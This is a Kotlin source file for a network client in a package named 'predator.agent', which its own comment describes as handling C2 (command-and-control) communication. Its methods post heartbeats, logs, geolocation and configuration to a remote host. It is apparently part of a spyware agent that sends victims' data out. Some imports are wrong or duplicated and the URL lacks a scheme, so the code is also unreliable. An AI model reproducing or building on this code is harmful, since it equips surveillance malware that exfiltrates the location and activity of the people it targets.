package com.predator.agent.network

import okhttp3.OkHttpClient
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.RequestBody.Companion.toResponseBody
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.Response
import okhttp3.ResponseBody.Companion.toResponseBody
import java.util.concurrent.TimeUnit

/**
 * NetworkClient - HTTP client for C2 communication
 */
class NetworkClient(
    private val host: String,
    private val port: Int,
    private val timeoutMs: Long = 30000
) {

    private val client: OkHttpClient = OkHttpClient.Builder()
        .connectTimeout(timeoutMs, TimeUnit.MILLISECONDS)
        .readTimeout(timeoutMs, TimeUnit.MILLISECONDS)
        .writeTimeout(timeoutMs, TimeUnit.MILLISECONDS)
        .retryOnConnectionFailure(true)
        .build()

    companion object {
        private val jsonMediaType = "application/json".toMediaType()
    }

    fun sendHeartbeat(heartbeat: String): Response {
        val requestBody = heartbeat.toRequestBody(jsonMediaType)
        return client.newCall(
            okhttp3.Request.Builder()
                .url("$host:$port")
                .post(requestBody)
                .build()
        ).execute()
    }

    fun sendLogs(logs: String): Response {
        val requestBody = logs.toRequestBody(jsonMediaType)
        return client.newCall(
            okhttp3.Request.Builder()
                .url("$host:$port")
                .post(requestBody)
                .build()
        ).execute()
    }

    fun sendGeo(geo: String): Response {
        val requestBody = geo.toRequestBody(jsonMediaType)
        return client.newCall(
            okhttp3.Request.Builder()
                .url("$host:$port")
                .post(requestBody)
                .build()
        ).execute()
    }

    fun sendConfig(config: String): Response {
        val requestBody = config.toRequestBody(jsonMediaType)
        return client.newCall(
            okhttp3.Request.Builder()
                .url("$host:$port")
                .post(requestBody)
                .build()
        ).execute()
    }
}
